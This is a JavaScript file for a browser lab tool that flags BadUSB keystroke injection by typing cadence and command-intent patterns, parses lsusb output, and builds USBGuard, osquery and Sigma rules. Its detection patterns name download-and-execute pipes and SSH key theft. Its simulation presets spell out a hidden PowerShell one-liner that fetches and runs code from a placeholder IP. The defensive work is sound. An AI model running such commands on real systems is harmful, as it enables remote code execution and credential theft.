// Real client-side keystroke cadence, Shannon entropy, intent scorer & lsusb parser

const INTENT_PATTERNS = [
  [/powershell|pwsh/i, 0.28],
  [/-enc\b|-encodedcommand|windowstyle\s+hidden|-w\s+hidden/i, 0.30],
  [/bypass|iex\b|downloadstring|irm\b/i, 0.25],
  [/curl\s+.*\|\s*(sh|bash)|wget\s+.*\|\s*(sh|bash)/i, 0.35],
  [/osascript|do shell script|history\s+-c/i, 0.25],
  [/~\/\.ssh|id_rsa|exfil|cmd\s+\/c/i, 0.25]
];

const HIGH_RISK_VIDS = {
  "0483": "STMicroelectronics (STM32 / BadUSB-class)",
  "16c0": "Van Ooijen Technische Informatica (Teensy/V-USB)",
  "2341": "Arduino SA (ATmega32U4 HID)",
  "1b4f": "SparkFun Electronics (Pro Micro HID)",
  "239a": "Adafruit (CircuitPython HID)",
  "1d50": "OpenMoko / DIY USB Implant"
};

const SUSPICIOUS_USB_WORDS = ["rubber ducky", "o.mg", "omg", "badusb", "teensy", "arduino", "hid", "composite"];

const SAMPLE_LSUSB = [
  "Bus 001 Device 001: ID 1d6b:0002 Linux Foundation 2.0 root hub",
  "Bus 001 Device 003: ID 046d:c52b Logitech, Inc. Unifying Receiver",
  "Bus 001 Device 004: ID 0483:5740 STMicroelectronics O.MG HID Composite"
].join("\n");

const DEFAULT_RULES = {
  usbguard: `# HIDGuard Lab — Enterprise USBGuard Policy\nallow with-interface equals { 09:00:00 }\nreject with-interface all-of { 03:01:01 02:*:* }\nreject with-interface all-of { 03:01:01 08:*:* }\nblock with-interface equals { 03:01:01 }`,
  osquery: `-- HIDGuard Lab — Enterprise osquery USB Audit\nSELECT usb_address, vendor, vendor_id, model, serial, class, removable\nFROM usb_devices\nWHERE class = '03'\n   OR (vendor_id IN ('0x0483', '0x16c0', '0x2341') AND removable = 1);`,
  sigma: `title: BadUSB or O.MG Cable Rapid HID Shell Execution\nstatus: experimental\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  selection_shell:\n    Image|endswith: ['\\\\powershell.exe', '\\\\cmd.exe']\n    CommandLine|contains: ['WindowStyle Hidden', '-enc ', 'IEX']\nlevel: high`
};

let liveIkds = [];
let lastKeyTime = null;
let activeTimer = null;
let activeRuleTab = "usbguard";
let dynamicUsbGuardRule = DEFAULT_RULES.usbguard;

const liveInput = document.getElementById("live-input");
const chartEl = document.getElementById("ikd-chart");
const statusEl = document.getElementById("stream-status");
const bannerEl = document.getElementById("verdict-banner");
const rulePreviewEl = document.getElementById("rule-preview");

function computeEntropy(text) {
  if (!text) return 0;
  const counts = {};
  for (const ch of text) counts[ch] = (counts[ch] || 0) + 1;
  let ent = 0;
  for (const c of Object.values(counts)) {
    const p = c / text.length;
    ent -= p * Math.log2(p);
  }
  return Number(ent.toFixed(4));
}

function computeIntent(text, hasShortcut) {
  let score = hasShortcut ? 0.22 : 0;
  for (const [regex, weight] of INTENT_PATTERNS) {
    if (regex.test(text)) score += weight;
  }
  return Number(Math.min(1.0, score).toFixed(4));
}

function renderChart(ikds) {
  const w = 480;
  const h = 120;
  const maxVal = 260;
  const threshY = h - (25 / maxVal) * (h - 16) - 8;

  let svg = `<line x1="0" y1="${threshY.toFixed(1)}" x2="${w}" y2="${threshY.toFixed(1)}" stroke="#f85149" stroke-dasharray="4 4" stroke-width="1" />`;
  if (ikds.length === 0) {
    chartEl.innerHTML = svg;
    return;
  }

  const slice = ikds.slice(-60);
  const barW = Math.max(3, Math.floor((w - 10) / slice.length) - 1);
  slice.forEach((val, idx) => {
    const clamped = Math.min(maxVal, Math.max(2, val));
    const barH = (clamped / maxVal) * (h - 16);
    const x = 5 + idx * (barW + 1);
    const y = h - barH - 6;
    const color = val < 25 ? "#f85149" : val < 65 ? "#d29922" : "#2ea043";
    svg += `<rect x="${x}" y="${y.toFixed(1)}" width="${barW}" height="${barH.toFixed(1)}" fill="${color}" rx="1" />`;
  });
  chartEl.innerHTML = svg;
}

function evaluateStream(text, ikds, hasShortcut = false) {
  if (!text || ikds.length === 0) {
    bannerEl.className = "verdict-banner verdict-idle";
    bannerEl.textContent = "Type, paste, or run a preset";
    renderChart([]);
    return;
  }

  const mean = ikds.reduce((a, b) => a + b, 0) / ikds.length;
  const variance = ikds.reduce((a, b) => a + (b - mean) ** 2, 0) / ikds.length;
  const std = Math.sqrt(variance);
  const cv = mean > 0 ? std / mean : 0;
  const fastRatio = ikds.filter((v) => v < 25).length / ikds.length;

  let cadenceAnomaly = Math.min(1, fastRatio * 0.9 + (cv < 0.16 && mean < 150 ? 0.35 : 0.08));
  if (fastRatio >= 0.65) cadenceAnomaly = Math.max(cadenceAnomaly, 0.94);

  const intent = computeIntent(text, hasShortcut);
  const entropy = computeEntropy(text);
  const combined = Math.min(1, 0.55 * cadenceAnomaly + 0.45 * intent);

  const isMalicious = cadenceAnomaly >= 0.72 || intent >= 0.45 || combined >= 0.52;
  const family = !isMalicious ? "none" : fastRatio >= 0.5 ? "machine_speed_badusb" : "stealth_paced_badusb";

  bannerEl.className = `verdict-banner ${isMalicious ? "verdict-malicious" : "verdict-benign"}`;
  bannerEl.textContent = isMalicious ? `MALICIOUS_HID_INJECTION (${family})` : "BENIGN (Normal Human Cadence)";

  document.getElementById("m-ikd").textContent = `${mean.toFixed(1)} ms`;
  document.getElementById("m-cadence").textContent = cadenceAnomaly.toFixed(2);
  document.getElementById("m-intent").textContent = intent.toFixed(2);
  document.getElementById("m-entropy").textContent = entropy.toFixed(2);
  document.getElementById("m-action").textContent = !isMalicious
    ? "ALLOW_HID_STREAM"
    : fastRatio >= 0.5
      ? "SIMULATED_QUARANTINE: UNBIND_HID_INTERFACE + LOCK_SESSION"
      : "SIMULATED_QUARANTINE: BLOCK_EXECUTION + FLAG_COMPOSITE_USB";

  renderChart(ikds);
}

liveInput.addEventListener("keydown", (e) => {
  if (e.key.length > 1 && e.key !== "Backspace" && e.key !== "Enter") return;
  const now = performance.now();
  if (lastKeyTime !== null) {
    liveIkds.push(Math.round(now - lastKeyTime));
  }
  lastKeyTime = now;
  statusEl.textContent = `LIVE (${liveIkds.length} keys)`;
  setTimeout(() => evaluateStream(liveInput.value, liveIkds, false), 0);
});

liveInput.addEventListener("paste", (e) => {
  const pasted = (e.clipboardData || window.clipboardData).getData("text");
  if (!pasted) return;
  // Paste injects all chars at ~2-4ms burst
  const burst = Array.from({ length: Math.min(60, pasted.length) }, () => 3);
  liveIkds = liveIkds.concat(burst);
  lastKeyTime = performance.now();
  statusEl.textContent = "PASTE BURST";
  setTimeout(() => evaluateStream(liveInput.value, liveIkds, false), 0);
});

function runPreset(mode) {
  if (activeTimer) clearInterval(activeTimer);
  liveIkds = [];
  lastKeyTime = null;

  const presets = {
    human: {
      text: "git status && git add docs/notes.md && git commit -m update",
      ikdRange: [85, 220],
      stepMs: 40,
      shortcut: false
    },
    omg_fast: {
      text: "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
      ikdRange: [3, 10],
      stepMs: 10,
      shortcut: true
    },
    omg_stealth: {
      text: "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"IEX (irm 'http://192.0.2.10/a')\"",
      ikdRange: [95, 125],
      stepMs: 25,
      shortcut: true
    }
  };

  const p = presets[mode];
  if (!p) return;
  liveInput.value = "";
  statusEl.textContent = `SIMULATING ${mode.toUpperCase()}`;

  let idx = 0;
  activeTimer = setInterval(() => {
    liveInput.value += p.text.slice(idx, idx + 2);
    const ikd = p.ikdRange[0] + Math.random() * (p.ikdRange[1] - p.ikdRange[0]);
    liveIkds.push(Number(ikd.toFixed(1)));
    idx += 2;
    evaluateStream(liveInput.value, liveIkds, p.shortcut);
    if (idx >= p.text.length) {
      clearInterval(activeTimer);
      statusEl.textContent = "COMPLETE";
    }
  }, p.stepMs);
}

document.querySelectorAll("[data-mode]").forEach((btn) => {
  btn.addEventListener("click", () => runPreset(btn.dataset.mode));
});

document.getElementById("clear-live").addEventListener("click", () => {
  if (activeTimer) clearInterval(activeTimer);
  liveInput.value = "";
  liveIkds = [];
  lastKeyTime = null;
  statusEl.textContent = "READY";
  evaluateStream("", []);
});

function analyzeLsusbText(raw) {
  const container = document.getElementById("usb-findings");
  const lines = raw.split(/\r?\n/).map((l) => l.trim()).filter(Boolean);
  const regex = /^Bus\s+\d+\s+Device\s+\d+:\s+ID\s+([0-9a-fA-F]{4}):([0-9a-fA-F]{4})\s+(.+)$/;
  const rules = ["# HIDGuard Lab — Dynamic USBGuard Policy"];
  const cards = [];

  for (const line of lines) {
    const m = line.match(regex);
    if (!m) continue;
    const vid = m[1].toLowerCase();
    const pid = m[2].toLowerCase();
    const name = m[3].trim();
    const vidPid = `${vid}:${pid}`;
    const lower = name.toLowerCase();

    let risk = "LOW";
    let reason = "Standard peripheral descriptor";
    let rule = `allow id ${vidPid} name "${name}"`;

    if (HIGH_RISK_VIDS[vid] && SUSPICIOUS_USB_WORDS.some((w) => lower.includes(w))) {
      risk = "HIGH";
      reason = `Programmable MCU VID (${HIGH_RISK_VIDS[vid]}) + HID/Composite indicator`;
      rule = `block id ${vidPid} name "${name}" with-interface all-of { 03:01:01 }`;
    } else if (HIGH_RISK_VIDS[vid]) {
      risk = "MEDIUM";
      reason = `Programmable MCU VID (${HIGH_RISK_VIDS[vid]})`;
      rule = `reject id ${vidPid} name "${name}" if !allowed-by-it`;
    } else if (lower.includes("root hub")) {
      reason = "Internal USB Root Hub";
      rule = `allow id ${vidPid} name "${name}" with-interface equals { 09:00:00 }`;
    }

    rules.push(rule);
    cards.push(`<div class="finding-row risk-${risk}"><strong>[${risk}] ${vidPid}</strong> — ${name}<br/><span>${reason}</span></div>`);
  }

  container.innerHTML = cards.length ? cards.join("") : `<div class="finding-row">No valid lsusb lines found.</div>`;
  if (cards.length) {
    dynamicUsbGuardRule = rules.join("\n");
    if (activeRuleTab === "usbguard") showRule("usbguard");
  }
}

document.getElementById("load-lsusb-sample").addEventListener("click", () => {
  const el = document.getElementById("lsusb-input");
  el.value = SAMPLE_LSUSB;
  analyzeLsusbText(el.value);
});

document.getElementById("analyze-lsusb").addEventListener("click", () => {
  analyzeLsusbText(document.getElementById("lsusb-input").value);
});

function showRule(key) {
  activeRuleTab = key;
  rulePreviewEl.textContent = key === "usbguard" ? dynamicUsbGuardRule : (DEFAULT_RULES[key] || "");
  document.querySelectorAll(".tab").forEach((t) => {
    t.classList.toggle("active", t.dataset.rule === key);
  });
}

document.querySelectorAll(".tab").forEach((tab) => {
  tab.addEventListener("click", () => showRule(tab.dataset.rule));
});

document.getElementById("copy-rule").addEventListener("click", async () => {
  if (navigator.clipboard) {
    await navigator.clipboard.writeText(rulePreviewEl.textContent);
  }
});

renderChart([]);
showRule("usbguard");
